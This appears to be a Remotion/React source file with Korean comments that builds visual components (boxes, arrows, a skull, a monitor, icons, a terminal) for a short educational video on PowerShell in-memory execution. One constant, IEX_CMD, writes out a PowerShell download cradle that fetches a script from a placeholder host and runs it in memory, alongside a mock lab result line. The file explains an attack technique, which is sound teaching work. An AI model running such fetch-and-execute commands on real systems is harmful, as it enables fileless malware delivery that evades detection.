import { interpolate, useCurrentFrame, useVideoConfig } from "remotion";
import {
  alpha,
  Caption,
  colors,
  Em,
  mono,
  motion,
  sans,
  Terminal,
} from "../../shared";
import { CAPTIONS } from "./captions";
import { SCENE_SPANS, SceneKey } from "./timing";

// 이 영상의 로컬 부품. 설계도(study/doc/shorts/powershell-in-memory-execution.html)의 도형을 옮긴 것이다.
// 색 약속: 메모리 = brand(인디고), 실행·정상 = success(초록), 디스크 없음·위험 = danger.

const CL = { extrapolateLeft: "clamp", extrapolateRight: "clamp" } as const;

// 장면 코드는 나레이션 절대 초로 쓴다. 장면 최상위에서 한 번만 부른다(Sequence 안에서 부르면 프레임이 어긋난다).
// 비주얼 시각은 자막 시작(T[i])에 붙여 쓴다 → 나레이션을 바꿔 captions.ts를 다시 만들면 같이 따라온다.
export const useClock = (key: SceneKey) => {
  const frame = useCurrentFrame();
  const { fps } = useVideoConfig();
  const [t0, end] = SCENE_SPANS[key];
  const now = t0 + frame / fps;
  const T = CAPTIONS[key].map((c) => c.from);
  return {
    now,
    T, // 자막 i가 시작하는 절대 초
    // 자막 i 구간 안의 p(0~1) 지점. 마지막 자막은 장면 끝까지를 구간으로 본다.
    mix: (i: number, p: number) => T[i] + ((T[i + 1] ?? end) - T[i]) * p,
    f: (abs: number) => Math.round((abs - t0) * fps), // <Sequence from>, Terminal의 at
    // at부터 dur초 동안 0 → 1. ramp는 ease-out, lin은 등속.
    ramp: (at: number, dur = 0.4) =>
      interpolate(now, [at, at + dur], [0, 1], {
        ...CL,
        easing: motion.easeOut,
      }),
    lin: (at: number, dur: number) =>
      interpolate(now, [at, at + dur], [0, 1], CL),
  };
};
export type Clock = ReturnType<typeof useClock>;

// 그 장면의 자막 전부. 문구·시각은 captions.ts(받아쓰기에 맞춘 생성물)에서 온다.
export const Caps: React.FC<{ scene: SceneKey }> = ({ scene }) => {
  const t0 = SCENE_SPANS[scene][0];
  return (
    <>
      {CAPTIONS[scene].map((cap) => (
        <Caption key={cap.from} from={cap.from - t0} to={cap.to - t0}>
          {cap.text
            .split("**")
            .map((part, i) => (i % 2 ? <Em key={i}>{part}</Em> : part))}
        </Caption>
      ))}
    </>
  );
};

// Stage 안의 세로 배치(쇼츠 Stage 폭 900).
export const Column: React.FC<{
  gap?: number;
  style?: React.CSSProperties;
  children: React.ReactNode;
}> = ({ gap = 40, style, children }) => (
  <div
    style={{
      width: 900,
      display: "flex",
      flexDirection: "column",
      alignItems: "center",
      gap,
      textAlign: "center",
      ...style,
    }}
  >
    {children}
  </div>
);

// 늦게 나오는 요소의 자리(높이 고정). 레이아웃이 밀리지 않게 한다.
export const Slot: React.FC<{
  h: number;
  gap?: number;
  children?: React.ReactNode;
}> = ({ h, gap = 20, children }) => (
  <div
    style={{
      height: h,
      flex: "none",
      display: "flex",
      justifyContent: "center",
      alignItems: "center",
      gap,
    }}
  >
    {children}
  </div>
);

// p = 등장 정도(0~1). Pop과 같은 모양(페이드 + 살짝 이동)인데 시각을 절대 초로 줄 때 쓴다.
export const Show: React.FC<{
  p: number;
  dx?: number;
  dy?: number;
  style?: React.CSSProperties;
  children?: React.ReactNode;
}> = ({ p, dx = 0, dy = 16, style, children }) => (
  <div
    style={{
      opacity: p,
      translate: `${(1 - p) * dx}px ${(1 - p) * dy}px`,
      ...style,
    }}
  >
    {children}
  </div>
);

export type Tone = "plain" | "brand" | "ok" | "mid" | "off";
const TONE: Record<Tone, React.CSSProperties> = {
  plain: {
    borderColor: colors.borderStrong,
    backgroundColor: colors.surface,
    color: colors.text,
  },
  brand: {
    borderColor: colors.brand,
    backgroundColor: colors.brandTint,
    color: colors.highlight,
  },
  ok: {
    borderColor: alpha(colors.success, 0.6),
    backgroundColor: colors.successTint,
    color: colors.success,
  },
  mid: {
    borderColor: colors.borderStrong,
    borderStyle: "dashed",
    backgroundColor: colors.surface,
    color: colors.textSecondary,
    fontWeight: 500,
  },
  off: {
    borderColor: alpha(colors.danger, 0.5),
    borderStyle: "dashed",
    backgroundColor: colors.surface,
    color: colors.textMuted,
  },
};

// 흐름 상자. show = 등장 정도(0~1), sub = 아래 작은 글자.
export const Box: React.FC<{
  tone?: Tone;
  show?: number;
  w?: number | string;
  h?: number;
  sub?: React.ReactNode;
  subMono?: boolean;
  icon?: React.ReactNode; // 있으면 왼쪽에 아이콘, 글자는 왼쪽 정렬
  style?: React.CSSProperties;
  children?: React.ReactNode;
}> = ({
  tone = "plain",
  show = 1,
  w = "100%",
  h = 120,
  sub,
  subMono = false,
  icon,
  style,
  children,
}) => (
  <div
    style={{
      width: w,
      minHeight: h,
      flex: "none",
      boxSizing: "border-box",
      display: "flex",
      flexDirection: icon ? "row" : "column",
      justifyContent: icon ? "flex-start" : "center",
      alignItems: "center",
      gap: icon ? 28 : 4,
      padding: icon ? "8px 44px" : "8px 16px",
      textAlign: icon ? "left" : "center",
      borderRadius: 14,
      borderWidth: 2,
      borderStyle: "solid",
      fontFamily: sans,
      fontSize: 34,
      fontWeight: 600,
      lineHeight: 1.25,
      opacity: show,
      translate: `0px ${(1 - show) * 16}px`,
      ...TONE[tone],
      ...style,
    }}
  >
    {icon ? (
      <div
        style={{
          width: 76,
          flex: "none",
          display: "flex",
          justifyContent: "center",
        }}
      >
        {icon}
      </div>
    ) : null}
    <div style={{ display: "flex", flexDirection: "column", gap: 4 }}>
      {children}
      {sub ? (
        <div
          style={{
            fontFamily: subMono ? mono : sans,
            fontSize: 24,
            fontWeight: 400,
            lineHeight: 1.3,
            color: colors.textMuted,
          }}
        >
          {sub}
        </div>
      ) : null}
    </div>
  </div>
);

// 흐름 화살표(↓, both면 ↕). 글리프 대신 SVG로 그린다.
export const ArrowDown: React.FC<{
  show?: number;
  both?: boolean;
  color?: string;
}> = ({ show = 1, both = false, color = colors.textDim }) => (
  <svg
    width={40}
    height={44}
    viewBox="0 0 40 44"
    style={{ opacity: show, flex: "none" }}
  >
    <path
      d={
        both
          ? "M20 6 V38 M10 16 L20 6 L30 16 M10 28 L20 38 L30 28"
          : "M20 4 V38 M10 28 L20 38 L30 28"
      }
      fill="none"
      stroke={color}
      strokeWidth={4}
      strokeLinecap="round"
      strokeLinejoin="round"
    />
  </svg>
);

// 해골. 이모지 금지라 SVG로 그렸다. eyes = 눈 채움 불투명도(불 들어오는 연출).
export const Skull: React.FC<{
  size: number;
  color?: string;
  eyes?: number;
}> = ({ size, color = colors.danger, eyes = 1 }) => (
  <svg
    width={size}
    height={size}
    viewBox="0 0 100 100"
    fill="none"
    stroke={color}
    strokeWidth={7}
    strokeLinecap="round"
    strokeLinejoin="round"
    style={{ display: "block" }}
  >
    <path d="M50 9C27 9 13 25 13 45c0 13 7 21 16 25v11c0 4 3 8 8 8h26c5 0 8-4 8-8V70c9-4 16-12 16-25C87 25 73 9 50 9z" />
    <circle cx="36" cy="47" r="9" fill={color} opacity={eyes} />
    <circle cx="64" cy="47" r="9" fill={color} opacity={eyes} />
    <path d="M50 58l-5 9h10z" fill={color} strokeWidth={3} />
    <path d="M42 78v11M50 78v11M58 78v11" strokeWidth={5} />
  </svg>
);

// 모니터(300×245). children은 화면 가운데(118×118), scan(0~1)은 화면을 위에서 아래로 훑는 선.
export const Monitor: React.FC<{
  scan?: number;
  children?: React.ReactNode;
}> = ({ scan = 0, children }) => (
  <div style={{ position: "relative", width: 300, height: 245 }}>
    <svg
      width={300}
      height={245}
      viewBox="0 0 220 180"
      fill="none"
      stroke={alpha(colors.text, 0.22)}
      strokeWidth={5}
      strokeLinejoin="round"
      strokeLinecap="round"
    >
      <rect
        x="8"
        y="8"
        width="204"
        height="132"
        rx="14"
        fill={colors.bgMuted}
      />
      <path d="M92 142 L86 166 H134 L128 142" />
      <path d="M66 170 H154" />
    </svg>
    <div
      style={{
        position: "absolute",
        left: 91,
        top: 42,
        width: 118,
        height: 118,
      }}
    >
      {children}
    </div>
    {scan > 0 && scan < 1 ? (
      <div
        style={{
          position: "absolute",
          left: 16,
          right: 16,
          top: 14 + scan * 166,
          height: 4,
          backgroundColor: alpha(colors.danger, 0.7),
        }}
      />
    ) : null}
  </div>
);

const ILL = {
  width: 120,
  height: 84,
  viewBox: "0 0 120 84",
  fill: "none",
  stroke: colors.textSecondary,
  strokeWidth: 5,
  strokeLinejoin: "round",
  strokeLinecap: "round",
} as const;

// 이메일 봉투.
export const Envelope: React.FC = () => (
  <svg {...ILL}>
    <rect x="6" y="6" width="108" height="72" rx="8" />
    <path d="M8 10 L60 48 L112 10" />
  </svg>
);

// 다운로드(화살표 + 받침).
export const DownloadMark: React.FC = () => (
  <svg {...ILL}>
    <path d="M60 6 V50 M40 32 L60 52 L80 32" />
    <path d="M14 54 V76 H106 V54" />
  </svg>
);

// 파일 이름 칩. bad = 위험한 파일.
export const FileChip: React.FC<{
  bad?: boolean;
  children: React.ReactNode;
}> = ({ bad = false, children }) => (
  <span
    style={{
      display: "inline-block",
      padding: "4px 14px",
      borderRadius: 10,
      border: `2px solid ${bad ? alpha(colors.danger, 0.6) : colors.borderStrong}`,
      fontFamily: mono,
      fontSize: 26,
      fontWeight: 500,
      lineHeight: 1.4,
      color: bad ? colors.danger : colors.text,
      whiteSpace: "nowrap",
    }}
  >
    {children}
  </span>
);

// 작은 X 표시(글리프 ✕ 대신). Pill 안에 넣어 쓴다.
export const XMark: React.FC<{ size?: number; color?: string }> = ({
  size = 30,
  color = colors.danger,
}) => (
  <svg width={size} height={size} viewBox="0 0 24 24" style={{ flex: "none" }}>
    <path
      d="M6 6 L18 18 M18 6 L6 18"
      fill="none"
      stroke={color}
      strokeWidth={3}
      strokeLinecap="round"
    />
  </svg>
);

// 지워진 글자(정적인 취소선).
export const Gone: React.FC<{ children: React.ReactNode }> = ({ children }) => (
  <span
    style={{
      textDecoration: "line-through",
      textDecorationColor: colors.danger,
      textDecorationThickness: 3,
    }}
  >
    {children}
  </span>
);

// 실행 결과 한 줄. 실습 VM의 호스트명·유저명은 가린다.
export const RESULT = "[+] 메모리에서 실행됨 → 호스트: DESKTOP-**** / 유저: ****";
export const IEX_CMD =
  "IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.10/test.ps1')";

// 터미널. Column이 가운데 정렬이라 그대로 두면 명령 줄까지 가운데로 간다 → 왼쪽 정렬로 감싼다.
export const Term: React.FC<React.ComponentProps<typeof Terminal>> = (props) => (
  <div style={{ textAlign: "left", flex: "none" }}>
    <Terminal {...props} />
  </div>
);

// ---------- 선 아이콘 (두 장면 이상에서 쓰는 것) ----------
// 드라이브(디스크).
export const DriveIcon: React.FC<{ size?: number; color?: string }> = ({
  size = 44,
  color = colors.textSecondary,
}) => (
  <svg
    width={size}
    height={(size * 34) / 44}
    viewBox="0 0 44 34"
    style={{ flex: "none" }}
  >
    <rect
      x="2"
      y="2"
      width="40"
      height="30"
      rx="7"
      fill="none"
      stroke={color}
      strokeWidth={3}
    />
    <path d="M2 21 H42" stroke={color} strokeWidth={3} />
    <circle cx="34" cy="27" r="2.2" fill={colors.success} />
  </svg>
);

// 메모리 칩.
export const ChipIcon: React.FC<{ size?: number; color?: string }> = ({
  size = 76,
  color = colors.highlight,
}) => (
  <svg
    width={size}
    height={size}
    viewBox="0 0 72 72"
    fill="none"
    stroke={color}
    strokeWidth={4}
    strokeLinecap="round"
    strokeLinejoin="round"
    style={{ flex: "none" }}
  >
    <rect x="14" y="14" width="44" height="44" rx="8" />
    <rect x="26" y="26" width="20" height="20" rx="3" />
    <path d="M26 6 V14 M36 6 V14 M46 6 V14 M26 58 V66 M36 58 V66 M46 58 V66" />
    <path d="M6 26 H14 M6 36 H14 M6 46 H14 M58 26 H66 M58 36 H66 M58 46 H66" />
  </svg>
);

// 실행(재생 버튼).
export const PlayIcon: React.FC<{ size?: number; color?: string }> = ({
  size = 64,
  color = colors.success,
}) => (
  <svg width={size} height={size} viewBox="0 0 64 64" style={{ flex: "none" }}>
    <circle
      cx="32"
      cy="32"
      r="28"
      fill={alpha(color, 0.15)}
      stroke={color}
      strokeWidth={3.5}
    />
    <path d="M26 20 L46 32 L26 44 Z" fill={color} />
  </svg>
);

// 방패(백신 · 보호 장치).
export const ShieldIcon: React.FC<{ size?: number; color?: string }> = ({
  size = 56,
  color = colors.success,
}) => (
  <svg
    width={size}
    height={(size * 64) / 56}
    viewBox="0 0 56 64"
    style={{ flex: "none" }}
  >
    <path
      d="M28 4 L50 12 V30 C50 44 41 54 28 60 C15 54 6 44 6 30 V12 Z"
      fill={alpha(color, 0.15)}
      stroke={color}
      strokeWidth={3.5}
      strokeLinejoin="round"
    />
    <path
      d="M18 31 L25 38 L39 23"
      fill="none"
      stroke={color}
      strokeWidth={4}
      strokeLinecap="round"
      strokeLinejoin="round"
    />
  </svg>
);
